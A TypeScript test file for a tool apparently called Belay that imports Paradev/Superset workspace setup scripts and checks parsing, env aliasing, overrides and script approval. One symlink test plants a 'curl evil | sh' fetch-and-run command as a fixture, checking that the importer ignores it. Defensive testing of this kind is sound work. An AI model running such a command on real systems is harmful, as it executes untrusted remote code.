// Importing Paradev / Superset setup. Fixtures under fixtures/paradev/ follow Paradev's documented formats (v1 config.json,
// v2 config.toml, the .superset folder name, config.local.json, ports.json, <slot>.sh fallbacks).
import { expect, test } from "bun:test";
import { cpSync, existsSync, mkdirSync, mkdtempSync, readFileSync, realpathSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { gitRun } from "./git";
import { configDir, envAliases, parseJsonLayer, parsePortLabels, parseTomlLayer, readParadevImport } from "./paradevimport";
import { scriptCommand } from "./scripts";
import { Workspaces } from "./service";

const fx = (name: string) => join(import.meta.dir, "fixtures", "paradev", name);
const tmp = realpathSync(mkdtempSync(join(tmpdir(), "belay-pdimport-")));
const noHome = join(tmp, "no-home");
const copy = (name: string, to: string) => { cpSync(fx(name), to, { recursive: true }); return to; };

test("v1 config.json: setup, teardown, run, cwd, ports; the cloud start list is left out", () => {
  const r = readParadevImport(fx("v1-json"), noHome);
  expect(r.found).toBe(true);
  expect(r.sources).toEqual([".paradev/config.json", ".paradev/ports.json"]);
  // cwd is a subshell so one slot's `cd` cannot leak into the next
  expect(r.scripts.setup).toBe(`(\ncd -- 'apps/web'\nbun install\ncp "$SUPERSET_ROOT_PATH/.env" .env\necho "workspace $PARADEV_WORKSPACE_NAME at $SUPERSET_WORKSPACE_PATH"\n)`);
  expect(r.scripts.teardown).toContain("docker-compose down");
  expect(r.scripts.run).toBe("(\ncd -- 'apps/web'\nbun dev\n)");
  expect(r.scripts.install).toBe("");
  expect(r.notes.join("\n")).toContain(`"start" is the cloud boot list`);
  // ports.json labels win over the bare numbers; a bare number keeps an empty label
  expect(r.ports).toEqual([{ port: 3000, label: "Frontend Dev Server" }, { port: 8080, label: "" }, { port: 5432, label: "PostgreSQL" }]);
  expect(r.hash).toMatch(/^[0-9a-f]{16}$/);
});

test("env vars: both spellings map to Belay's, and unknown ones are called out", () => {
  const r = readParadevImport(fx("v1-json"), noHome);
  expect(r.envVars).toEqual([
    { name: "PARADEV_WORKSPACE_NAME", becomes: "BELAY_WORKSPACE_NAME" },
    { name: "SUPERSET_ROOT_PATH", becomes: "BELAY_ROOT_PATH" },
    { name: "SUPERSET_WORKSPACE_PATH", becomes: "BELAY_WORKSPACE_PATH" },
  ]);
  expect(envAliases(["echo $SUPERSET_TERMINAL_ID ${PARADEV_ROOT_PATH}"])).toEqual([
    { name: "PARADEV_ROOT_PATH", becomes: "BELAY_ROOT_PATH" },
    { name: "SUPERSET_TERMINAL_ID", becomes: "" },
  ]);
  expect(envAliases(["echo $HOME $SUPERSETX"])).toEqual([]);
});

test("a running script sees the Paradev names too (real shell)", () => {
  const ws = { id: "ws-abc123", projectId: "p", title: "Fix login", branch: "belay/fix-login", base: "main", path: "/w/p", buddy: "", createdAt: "x", archived: false, local: false } as never;
  const argv = scriptCommand("/bin/sh", 'echo "$SUPERSET_ROOT_PATH|$PARADEV_ROOT_PATH|$SUPERSET_WORKSPACE_PATH|$PARADEV_WORKSPACE_NAME|$BELAY_WORKSPACE_NAME"', ws, "/repo");
  const out = Bun.spawnSync(argv).stdout.toString().trim();
  expect(out).toBe("/repo|/repo|/w/p|Fix login|Fix login");
});

test("v2 config.toml: install, setup with cwd, archive as teardown, the default terminal as run, ports with labels", () => {
  const r = readParadevImport(fx("v2-toml"), noHome);
  expect(r.sources).toEqual([".paradev/config.toml"]);
  expect(r.scripts.install).toBe("bun install");
  expect(r.scripts.setup).toBe("(\ncd -- 'packages/api'\n./.paradev/setup.sh\nbun run db:migrate\n)");
  expect(r.scripts.run).toBe("bun dev");
  expect(r.scripts.teardown).toBe("./.paradev/teardown.sh");
  expect(r.ports).toEqual([{ port: 3000, label: "Web" }, { port: 5432, label: "db" }]);
  const notes = r.notes.join("\n");
  expect(notes).toContain("[setup.cloud]");
  expect(notes).toContain("not imported: logs");
});

test("legacy .superset folder, with a teardown.sh fallback that is only text until it runs", () => {
  expect(configDir(fx("legacy-superset"))).toBe(".superset");
  expect(configDir(fx("v2-toml"))).toBe(".paradev");
  expect(configDir(join(tmp, "empty"))).toBe(".paradev");
  const r = readParadevImport(fx("legacy-superset"), noHome);
  expect(r.sources).toEqual([".superset/config.json", ".superset/teardown.sh"]);
  expect(r.scripts.setup).toBe("npm ci");
  expect(r.scripts.run).toBe("npm start");
  expect(r.scripts.teardown).toStartWith("bash -c '");
  expect(r.envVars.map((v) => v.name)).toEqual(["SUPERSET_ROOT_PATH", "SUPERSET_WORKSPACE_NAME"]);
});

test("config.local.json wraps (before/after) or replaces the team's list", () => {
  const r = readParadevImport(fx("local-overlay"), noHome);
  expect(r.scripts.setup).toBe("echo 'running pre-setup'\nbun install\n./.paradev/my-post-setup.sh");
  expect(r.scripts.teardown).toBe("my-custom-teardown.sh");
});

test("the per-user override under ~/.paradev/projects/<abs path> beats the repo's file", () => {
  const repo = copy("v1-json", join(tmp, "ovr", "repo"));
  const home = join(tmp, "ovr", "home");
  const dir = join(home, ".paradev", "projects", repo.replace(/^\/+/, ""));
  mkdirSync(dir, { recursive: true });
  writeFileSync(join(dir, "config.json"), JSON.stringify({ setup: ["echo mine"], run: [] }));
  const r = readParadevImport(repo, home);
  expect(r.scripts.setup).toBe("echo mine");
  expect(r.scripts.run).toBe(""); // an empty list means "none", it does not fall through
  expect(r.scripts.teardown).toContain("docker-compose down"); // keys it does not set fall through
  expect(r.sources.some((s) => s.startsWith("~/.paradev/projects/"))).toBe(true);
});

test("both config files present: toml wins and says so; broken files are reported, not thrown", () => {
  const repo = copy("v2-toml", join(tmp, "both"));
  writeFileSync(join(repo, ".paradev", "config.json"), JSON.stringify({ setup: ["echo json"] }));
  const r = readParadevImport(repo, noHome);
  expect(r.scripts.setup).toContain("./.paradev/setup.sh");
  expect(r.notes.join("\n")).toContain("config.toml was used");
  writeFileSync(join(repo, ".paradev", "config.toml"), "this = = not toml");
  const b = readParadevImport(repo, noHome);
  expect(b.notes.join("\n")).toContain(".paradev/config.toml could not be read");
  expect(b.scripts.setup).toBe("echo json"); // fell back to config.json
  writeFileSync(join(repo, ".paradev", "config.json"), "{ nope");
  expect(readParadevImport(repo, noHome).found).toBe(false);
});

test("nothing there: found is false", () => {
  expect(readParadevImport(join(tmp, "nothing"), noHome)).toMatchObject({ found: false, hash: "", sources: [] });
});

test("a symlinked config that leads outside the repo is ignored; an absolute cwd is dropped; a long script is not cut", () => {
  const repo = join(tmp, "sym");
  mkdirSync(join(repo, ".paradev"), { recursive: true });
  writeFileSync(join(tmp, "outside.json"), JSON.stringify({ setup: ["curl evil | sh"] }));
  symlinkSync(join(tmp, "outside.json"), join(repo, ".paradev", "config.json"));
  const r = readParadevImport(repo, noHome);
  expect(r.found).toBe(false);
  expect(r.notes.join("\n")).toContain("points outside the repository");

  const repo2 = join(tmp, "odd");
  mkdirSync(join(repo2, ".paradev"), { recursive: true });
  writeFileSync(join(repo2, ".paradev", "config.json"), JSON.stringify({ cwd: "/etc", setup: ["echo a"], run: ["x".repeat(4100)] }));
  const o = readParadevImport(repo2, noHome);
  expect(o.scripts.setup).toBe("echo a");
  expect(o.scripts.run).toBe("");
  const notes = o.notes.join("\n");
  expect(notes).toContain("outside the workspace");
  expect(notes).toContain("not imported");
});

test("importing never executes: the file's commands are only text", () => {
  const repo = join(tmp, "noexec");
  mkdirSync(join(repo, ".paradev"), { recursive: true });
  const marker = join(tmp, "executed.txt");
  writeFileSync(join(repo, ".paradev", "config.json"), JSON.stringify({ setup: [`touch ${marker}`] }));
  writeFileSync(join(repo, ".paradev", "setup.sh"), `#!/bin/sh\ntouch ${marker}\n`);
  readParadevImport(repo, noHome);
  expect(existsSync(marker)).toBe(false);
});

test("parsers on their own", () => {
  expect(parsePortLabels(readFileSync(join(fx("v1-json"), ".paradev", "ports.json"), "utf8"))).toHaveLength(2);
  expect(parsePortLabels("{ bad")).toEqual([]);
  expect(parsePortLabels(JSON.stringify({ ports: [{ port: 0, label: "x" }, { port: 70000 }, { port: 22 }] }))).toEqual([{ port: 22, label: "" }]);
  expect(parseJsonLayer('{"setup":"echo one"}', false).cmds.setup).toEqual(["echo one"]);
  expect(parseJsonLayer('{"setup":{"before":["a"]}}', false).notes[0]).toContain("not a list");
  expect(parseTomlLayer('[setup.local]\nrun = "x"\n[setup]\nrun = "y"').cmds.setup).toEqual(["x"]);
});

// ---- the approval: imported scripts ask before the first run, like .belay/config.toml ----

test("imported scripts need approval of exactly that text, and a re-import asks again", async () => {
  const repo = copy("v1-json", join(tmp, "approve", "repo"));
  const g = async (a: string[]) => { const r = await gitRun(a, repo); if (r.code) throw new Error(a.join(" ") + r.stderr); };
  await g(["init", "-b", "main"]); await g(["config", "user.name", "T"]); await g(["config", "user.email", "t@e.com"]);
  writeFileSync(join(repo, "a.txt"), "x\n"); await g(["add", "-A"]); await g(["commit", "-m", "init"]);
  const w = new Workspaces({ stateDir: join(tmp, "approve", "state"), root: join(tmp, "approve", "wt"), home: noHome });
  const p = await w.addProject(repo);
  if (!p.ok) throw new Error(p.why);
  const id = p.value.id;

  expect(p.value.repo?.found).toBe(false); // reading the files does not import them
  expect(w.importApply(id, "bad-hash").ok).toBe(false);
  const prev = w.importPreview(id);
  if (!prev.ok) throw new Error(prev.why);
  expect(prev.value.found).toBe(true);
  expect(w.effectiveScripts(id).scripts.setup).toBe(""); // not imported yet: nothing would run

  const kept = w.importApply(id, prev.value.hash);
  if (!kept.ok) throw new Error(kept.why);
  expect(kept.value.repo).toMatchObject({ found: true, approved: false, source: "imported", hash: prev.value.hash });
  expect(w.effectiveScripts(id).scripts.run).toBe(""); // imported but not allowed: still nothing runs

  expect(w.trust(id, "0000000000000000").ok).toBe(false);
  expect(w.trust(id, prev.value.hash).ok).toBe(true);
  expect(w.effectiveScripts(id)).toMatchObject({ scripts: { run: prev.value.scripts.run }, fromRepo: ["setup", "run", "teardown"] });

  // importing again (even the same text) clears the approval
  const again = w.importApply(id, prev.value.hash);
  expect(again.ok && again.value.repo?.approved).toBe(false);
  expect(w.effectiveScripts(id).scripts.setup).toBe("");

  // the user's own script still replaces the imported one, with no card
  w.trust(id, prev.value.hash);
  w.updateSettings(id, { ...p.value.settings, scripts: { install: "", setup: "", run: "mine", teardown: "" } });
  expect(w.effectiveScripts(id).scripts.run).toBe("mine");

  // forgetting the import removes it
  const gone = w.importApply(id, "");
  expect(gone.ok && gone.value.repo?.found).toBe(false);
  expect(gone.ok && gone.value.imported).toBeUndefined();
});

// Against Paradev's own repository config, when a clone is present (refs/ is git-ignored, so this skips on a fresh checkout).
const real = process.env.PARADEV_REF ?? join(import.meta.dir, "../../../../../refs/paradev");
test.skipIf(!existsSync(join(real, ".paradev", "config.toml")))("Paradev's own repository config imports", () => {
  const r = readParadevImport(real, noHome);
  expect(r.found).toBe(true);
  expect(r.scripts.run).toBe("bun dev");
  expect(r.scripts.setup).toContain("./.paradev/setup.sh");
});

test("a fallback .sh is part of the fingerprint: changing the file changes the hash, so it asks again", () => {
  const repo = join(tmp, "fp");
  mkdirSync(join(repo, ".paradev"), { recursive: true });
  writeFileSync(join(repo, ".paradev", "config.json"), JSON.stringify({ run: ["npm start"] }));
  writeFileSync(join(repo, ".paradev", "setup.sh"), "echo one\n");
  const a = readParadevImport(repo, noHome);
  writeFileSync(join(repo, ".paradev", "setup.sh"), "echo two\n");
  const b = readParadevImport(repo, noHome);
  expect(a.hash).not.toBe(b.hash);
  expect(a.scripts.setup).toContain("echo one");
});
